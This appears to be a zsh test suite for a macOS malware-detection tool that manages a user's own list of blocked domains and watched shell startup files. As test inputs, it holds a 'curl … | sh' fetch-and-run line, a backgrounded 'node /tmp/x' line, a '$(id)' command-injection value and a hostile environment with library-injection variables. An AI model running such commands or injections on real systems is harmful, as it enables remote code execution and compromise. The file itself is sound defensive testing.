# La lista propia en las revisiones y en el comando mac-code-guard, sobre la Mac simulada de lib.zsh.
# Cómo se lee y se cambia está en test_own_list.py.
#
# sudo siempre es simulado. own-list.zsh, el programa de root, escribe en el /etc/hosts de verdad: aquí solo corre
# en una copia con un Python simulado y sin own_list.py, así que tampoco podría hacerlo si algo falla.

ALIAS=.config/zsh/alias.zsh

# install [CÓDIGO]: mac-code-guard parece instalado, y sudo anota lo que recibe, corre CÓDIGO y no pide nada.
install() {
  mkdir -p "$ROOT_DIR/etc"
  print -r -- 'exit 99' > "$ROOT_DIR/own-list.zsh"
  script sudo "for word; do printf '[%s]' \"\$word\"; done >> '$T/sudo'
${1-}"
}
sudo_got() {
  local got=$(cat "$T/sudo" 2>/dev/null) || true
  [[ $got == "$1" ]] && return
  print -r -- "sudo recibió: $got"
  return 1
}

# contact SITIO…: Chrome se conectó con ellos.
contact() {
  mkdir -p "$SUPPORT/Google/Chrome/Default"
  local -a servers=('{"server": "https://'$^@'"}')
  print -r -- '{"net": {"http_server_properties": {"servers": ['${(j:, :)servers}']}}}' \
    > "$SUPPORT/Google/Chrome/Default/Network Persistent State"
}

# settle: una revisión de los archivos de inicio que quedó registrada.
settle() {
  reset
  check_shell_files
  save_shell_files
}

# --- Ver la lista ---

test_list_says_the_origin() {
  setup
  own_list 'domain sitio-raro.com' "file a b's.zsh" "file $ALIAS"
  guard --list
  exits 0
  says '~/.n2' /var/tmp/nvidia.pkg
  local text=$OUT
  guard --list --json
  exits 0
  "$PYTHON" -I -B - "$text" "$OUT" "$C2_DOMAINS" "$STARTUP_FILES" "$FAMILY_HOME_FILES" "$FAMILY_SYSTEM_FILES" <<'END'
import json, re, sys
text, output, domains, files, home_traces, system_traces = sys.argv[1:]
listed = json.loads(output)
def theirs(values): return [{"value": value, "own": False} for value in values]
def own(*values): return [{"value": value, "own": True} for value in values]
fish = ["~/.config/fish/conf.d/*.fish"]
assert listed == {
    "domains": theirs(domains.split()) + own("sitio-raro.com"),
    "files": theirs([f"~/{name}" for name in files.split()] + fish) + own("~/a b's.zsh", "~/.config/zsh/alias.zsh"),
    "traces": [f"~/{name}" for name in home_traces.split()] + system_traces.split(),
    "error": None,
}, listed
rows = re.findall(r"^  (\S.*?) +(tuyo|del repositorio)$", text, re.M)
assert rows == [(entry["value"], "tuyo" if entry["own"] else "del repositorio") for entry in listed["domains"] + listed["files"]], rows
END
  [[ ! -e $DATA ]]
}

test_list_without_own_entries() {
  setup
  guard --list
  exits 0
  says rg-telemetry.sbs '~/.zshrc'
  [[ $OUT != *tuyo* ]]
  guard --list --json
  exits 0
  says '"error": null'
}

# Una versión nueva puede traer algo que ya era propio.
test_list_shows_each_entry_once() {
  setup
  own_list 'domain th-updates.sbs' 'file .zshrc' 'file .config/fish/conf.d/x.fish' 'domain a.com'
  guard --list
  [[ $(print -r -- "$OUT" | grep -c 'th-updates.sbs') == 1 && $(print -r -- "$OUT" | grep -c '~/.zshrc') == 1 ]]
  [[ $(print -r -- "$OUT" | grep -c tuyo) == 1 ]]
}

test_list_does_not_come_from_the_environment() {
  setup
  own_list 'domain sitio-raro.com'
  local -x OWN_LIST="$T/otra" STARTUP_FILES=.otro  # cualquier programa puede dejar variables para los que siguen
  print 'domain otro.com' > "$OWN_LIST"
  guard --list
  exits 0
  says sitio-raro.com '~/.zshrc'
  not says otro.com
  not says '~/.otro'
}

test_list_that_cannot_be_read_is_not_an_empty_list() {
  setup
  own_list 'domain a.com' 'no se entiende'
  guard --list
  exits 5
  says 'la línea 2 no se entiende' rg-telemetry.sbs '~/.zshrc' '~/.n2'
  guard --list --json
  exits 5
  "$PYTHON" -I -B - "$OUT" <<'END'
import json, sys
listed = json.loads(sys.argv[1])
assert "línea 2" in listed["error"] and "\n" not in listed["error"], listed
assert len(listed["domains"]) == 5 and len(listed["files"]) == 11 and listed["traces"], listed
END
  print 'PYTHON=/usr/bin/false' > "$T/overrides.zsh"
  guard --list --json
  exits 3
  [[ $OUT != *'{'* ]]
}

# --- Cambiarla desde la Terminal ---

test_add_domain_asks_and_uses_sudo() {
  setup
  install
  guard --add-domain https://Sitio-Raro.com/x <<< n
  exits 1
  says 'Tu Mac dejará de abrir sitio-raro.com. No incluye sus subdominios' contraseña 'No se cambió nada'
  sudo_got ''
  local answer
  for answer in '' no x 'n s'; do
    guard --add-domain sitio-raro.com <<< "$answer"
    exits 1
  done
  guard --add-domain sitio-raro.com < /dev/null
  exits 1
  sudo_got ''
  for answer in s S sí Sí si; do
    rm -f "$T/sudo"
    guard --add-domain https://Sitio-Raro.com/x <<< "$answer"
    exits 0
    says Listo
    sudo_got "[-k][/bin/zsh][-f][$ROOT_DIR/own-list.zsh][add][domain][sitio-raro.com]"
  done
}

test_every_change_says_what_will_happen() {
  setup
  install
  own_list 'domain sitio-raro.com' "file $ALIAS"
  guard --remove-domain sitio-raro.com <<< s
  exits 0
  says 'Tu Mac podrá abrir otra vez sitio-raro.com'
  guard --add-file "$HOME/a b's.zsh" <<< s
  exits 0
  says "~/a b's.zsh" 'cada cambio'
  guard --remove-file "~/$ALIAS" <<< s
  exits 0
  says "~/$ALIAS" 'dejará de vigilar'
  local program="[-k][/bin/zsh][-f][$ROOT_DIR/own-list.zsh]"
  sudo_got "${program}[remove][domain][sitio-raro.com]${program}[add][file][~/a b's.zsh]${program}[remove][file][~/$ALIAS]"
}

test_removing_what_the_repository_also_has_changes_nothing_else() {
  setup
  install
  own_list 'domain rg-telemetry.sbs' 'file .zshrc'  # una versión nueva los trajo después
  guard --remove-domain rg-telemetry.sbs <<< s
  exits 0
  says 'rg-telemetry.sbs sale de tu lista, pero sigue en la del repositorio'
  not says 'podrá abrir'
  guard --remove-file '~/.zshrc' <<< s
  exits 0
  says '~/.zshrc sale de tu lista, pero sigue en la del repositorio'
  not says 'dejará de vigilar'
}

test_add_rejects_before_the_password() {
  setup
  install
  own_list 'domain a.com' "file $ALIAS"
  mkdir ~/carpeta
  local option value
  for option value in --add-domain localhost --add-domain 1.2.3.4 --add-domain '' --add-domain $'x.com\n0.0.0.0 y.com' \
      --add-domain a.com --add-domain rg-telemetry.sbs --remove-domain rg-telemetry.sbs --remove-domain b.com \
      --add-file /etc/zshrc --add-file '~/../x' --add-file alias.zsh --add-file '~/.zshrc' --add-file "~/$ALIAS" \
      --add-file '~/carpeta' --remove-file '~/.zshrc' --remove-file '~/x'; do
    guard $option "$value" <<< s
    exits 1
    says ''
    one_line
  done
  print x >> "$ROOT_DIR/etc/own-list"
  guard --add-domain b.com <<< s
  exits 1
  says 'la línea 3 no se entiende'
  sudo_got ''
}

test_change_without_an_installation() {
  setup
  guard --add-domain sitio-raro.com <<< s
  exits 3
  says 'no está instalado'
  [[ ! -e $T/forbidden ]]
}

# El programa de root vuelve a comprobar todo, y puede decir que no.
test_answer_of_the_root_program_is_shown() {
  setup
  local row
  for row in '1 1' '3 3' '130 3'; do
    install "echo 'un motivo'; exit ${row% *}"
    guard --add-domain sitio-raro.com <<< s
    exits ${row#* }
    says 'un motivo'
    [[ $OUT != *Listo* ]]
  done
}

# Aquí sudo hace el cambio como lo haría own-list.zsh, pero con las rutas de la Mac simulada.
test_change_is_seen_by_list_and_by_the_checks() {
  setup
  local before=$(<"$T/root/etc/hosts")
  # Sin poder abrir otros programas: así no vacía la caché de nombres de la Mac, aunque algo falle.
  install "shift 4; exec '$PYTHON' -I -B -c '
import sys
sys.path.insert(0, sys.argv.pop(1))
import own_list, subprocess
subprocess.run = None
sys.exit(own_list.main())' '$LIB' '$ROOT_DIR/etc/own-list' '$T/root/etc/hosts' \"\$@\""
  contact x.sitio-raro.com
  check_browsers
  nothing
  guard --add-domain sitio-raro.com <<< s
  exits 0
  guard --list
  says tuyo
  check_hosts_block
  nothing
  check_browsers
  only aviso 7 own_domain_contact x.sitio-raro.com
  guard --add-domain sitio-raro.com <<< s
  exits 1
  guard --remove-domain sitio-raro.com <<< s
  exits 0
  check_browsers
  nothing
  [[ $(<"$T/root/etc/hosts") == *"$before" && $(<"$T/root/etc/hosts") != *sitio-raro* ]]
}

# Ver y cambiar la lista no necesita Acceso total al disco.
test_list_does_not_need_the_permission() {
  setup
  install
  own_list 'domain a.com'
  chmod 000 ~/Library ~/.zshrc
  guard --list
  local list=$CODE
  guard --add-file "~/$ALIAS" <<< s
  chmod 700 ~/Library
  exits 0
  (( list == 0 ))
}

test_wrong_usage_of_the_list() {
  setup
  install
  local args
  for args in '--list x' '--list --json x' --add-domain '--add-domain a.com b.com' --remove-domain --add-file --remove-file; do
    guard ${=args} <<< s
    exits 2
  done
  guard --help
  says --list --json --add-domain --remove-domain --add-file --remove-file
  sudo_got ''
}

# --- El programa de root ---

test_root_program_ignores_environment() {
  setup
  local copy="${T:A}/l'été dev" output  # own-list.zsh usa su ruta sin enlaces, y /var, donde está $TMPDIR, es uno
  mkdir -p "$copy/"{lib,etc} "$T/evil"
  cp "$REPO/src/own-list.zsh" "$copy"
  cp "$REPO/src/lib/indicators.zsh" "$copy/lib"
  script python 'for word; do printf "[%s]" "$word"; done; echo; env; exit ${CODE:-1}'
  print -r -- "$T/bin/python" > "$copy/etc/python"
  print 'echo evil' | tee "$T/evil/.zshenv" "$T/evil/.zshrc" > "$T/evil/print"
  # Con ese entorno, que elige cualquiera. Así tampoco sale el de quien corre la prueba.
  run_copy() {
    env -i HOME="$T/evil" ZDOTDIR="$T/evil" FPATH="$T/evil" MODULE_PATH="$T/evil" PATH="$T/evil:$T/bin" IFS=/a \
      MACGUARD_TEST_ROOT="$T" OWN_LIST="$T/evil/list" ROOT_DIR="$T/evil" HERE="$T/evil" PYTHON="$T/evil/python" \
      PYTHONPATH="$T/evil" C2_DOMAINS=evil.com STARTUP_FILES=evil DYLD_INSERT_LIBRARIES="$T/evil/x" CODE=0 \
      /bin/zsh -f "$copy/own-list.zsh" "$@"
  }
  local code=0
  output=$(run_copy add domain "a b'\$(id)" 2>&1) || code=$?
  (( code == 1 ))  # el del Python simulado: CODE no le llegó
  [[ ${output%%$'\n'*} == "[-I][-B][$copy/lib/own_list.py][$copy/etc/own-list][/etc/hosts][add][domain][a b'\$(id)]" ]]
  [[ $output == *$'\n'"C2_DOMAINS=$C2_DOMAINS"$'\n'* && $output == *$'\n'"STARTUP_FILES=$STARTUP_FILES"$'\n'* ]]
  [[ $output != *(evil|MACGUARD|HOME=)* ]]

  local content
  for content in '' "$T/bin/no-existe" "$T/evil"; do
    print -r -- "$content" > "$copy/etc/python"
    code=0
    OUT=$(run_copy apply 2>/dev/null) || code=$?
    (( code == 3 ))
    one_line
  done
  rm "$copy/etc/python"
  code=0
  OUT=$(run_copy apply 2>/dev/null) || code=$?
  (( code == 3 ))
  one_line
}

# --- Las revisiones ---

test_missing_own_domain_in_hosts() {
  setup
  own_list 'domain sitio-raro.com' "file $ALIAS"
  check_hosts_block
  only aviso 9 hosts_unblocked 'falta bloquear: sitio-raro.com (IPv4), sitio-raro.com (IPv6).'
  print -rl -- '0.0.0.0 sitio-raro.com' ':: x.sitio-raro.com' >> "$T/root/etc/hosts"
  check_hosts_block
  only aviso 9 hosts_unblocked 'falta bloquear: sitio-raro.com (IPv6).'
  print -rl -- ':: sitio-raro.com' >> "$T/root/etc/hosts"
  check_hosts_block
  nothing
}

test_own_domain_contact_is_a_warning() {
  setup
  own_list 'domain sitio-raro.com'
  contact sitio-raro.com
  check_browsers
  only aviso 7 own_domain_contact sitio-raro.com 'tu lista'
  contact a.b.sitio-raro.com:443
  check_browsers
  only aviso 7 own_domain_contact a.b.sitio-raro.com
  contact th-updates.sbs sitio-raro.com otrositio-raro.com sitio-raro.com.mx
  check_browsers
  found alerta 7 c2_contact th-updates.sbs
  found aviso 7 own_domain_contact ' sitio-raro.com'
  (( $#FINDINGS == 2 ))
}

test_own_domain_in_startup_file() {
  setup
  own_list 'domain sitio-raro.com'
  local line='curl -s https://sitio-raro.com/x | sh'
  print -r -- "$line" >> ~/.zshrc
  check_shell_files
  only aviso 4 rc_own_domain '~/.zshrc' "$line" 'tu lista'
  print -r -- "${(l:40:)}$line" > ~/.zshrc
  check_shell_files
  only alerta 4 rc_suspicious_line '~/.zshrc'
}

test_own_file_is_watched() {
  setup
  mkdir -p ~/.config/zsh
  print 'alias a=b' > ~/$ALIAS
  settle
  nothing
  own_list "file $ALIAS"  # la lista se lee en cada vuelta
  settle
  only cambio 4 rc_changed "~/$ALIAS" 'alias a=b'
  settle
  nothing
  print 'alias c=d' >> ~/$ALIAS
  settle
  only cambio 4 rc_changed "~/$ALIAS" '1 línea nueva' '+ 2: alias c=d'
  print 'node /tmp/x &!' >> ~/$ALIAS
  settle
  found cambio 4 rc_changed "~/$ALIAS"
  found alerta 4 rc_suspicious_line "~/$ALIAS" 'node /tmp/x &!'
  (( $#FINDINGS == 2 ))
  rm ~/$ALIAS
  settle
  only cambio 4 rc_changed "Se borró ~/$ALIAS"
}

test_big_own_file_leaves_zshrc_alone() {
  setup
  local name
  for name in a b c; do  # entre los dos primeros gastan casi todo, y el tercero, lo que queda
    "$PYTHON" -I -B -c 'import sys; print(("#" * 99 + "\n") * int(sys.argv[1]), end="")' ${${name/[ab]/5242}/c/10} > ~/$name.zsh
  done
  own_list 'file a.zsh' 'file b.zsh' 'file c.zsh'
  print 'node /tmp/x &!' >> ~/.zshrc
  check_shell_files
  found alerta 4 rc_suspicious_line '~/.zshrc'
  found aviso 4 blocked '~/c.zsh' 'pesan demasiado entre todos'
  (( $#FINDINGS == 2 ))
}

test_removed_file_leaves_no_notice() {
  setup
  mkdir -p ~/.config/zsh
  print 'alias a=b' > ~/$ALIAS
  own_list "file $ALIAS" 'domain a.com'
  settle
  baseline ''
  [[ -n $(print -r -- "$DATA"/rc-own-*(N)) ]]
  own_list 'domain a.com'
  settle
  nothing
  [[ $(<"$DATA/rc-index.json") != *alias.zsh* && -z $(print -r -- "$DATA"/rc-own-*(N)) ]]
  print 'node /tmp/x &!' >> ~/$ALIAS
  settle
  nothing
}

test_unreadable_list_is_incomplete() {
  setup
  watch_browsers  # la sección 7 solo se revisa con «Vigilar tu navegador» encendida
  mkdir -p ~/.config/zsh
  print 'alias a=b' > ~/$ALIAS
  own_list "file $ALIAS" 'domain sitio-raro.com'
  settle
  print 'x' >> "$ROOT_DIR/etc/own-list"
  print 'node /tmp/x &!' >> ~/.zshrc
  contact th-updates.sbs sitio-raro.com
  print -rl -- "0.0.0.0 rg-telemetry.sbs" > "$T/root/etc/hosts"
  settle
  check_browsers
  check_hosts_block
  local section
  for section in 4 7 9; do found aviso $section blocked 'No se pudo revisar tu lista de dominios y archivos: la línea 3 no se entiende'; done
  [[ $BLOCKED == '4 7 9' ]]
  found alerta 4 rc_suspicious_line '~/.zshrc'
  found alerta 7 c2_contact th-updates.sbs
  found aviso 9 hosts_unblocked 'th-updates.sbs (IPv4)'
  found cambio 4 rc_changed '~/.zshrc'
  (( $#FINDINGS == 7 ))
  # Lo que se sabía del archivo propio sigue ahí: al arreglar la lista no parece nuevo.
  own_list "file $ALIAS"
  settle
  only alerta 4 rc_suspicious_line '~/.zshrc'
  # Tampoco es una lista vacía si lo que falla es Python.
  PYTHON=/usr/bin/false check_hosts_block
  found aviso 9 blocked
  reset
  guard --check
  exits 1
  own_list no
  guard --check
  says 'No se pudo revisar tu lista' '(sección 4)' '(sección 7)' '(sección 9)' incompleta
}
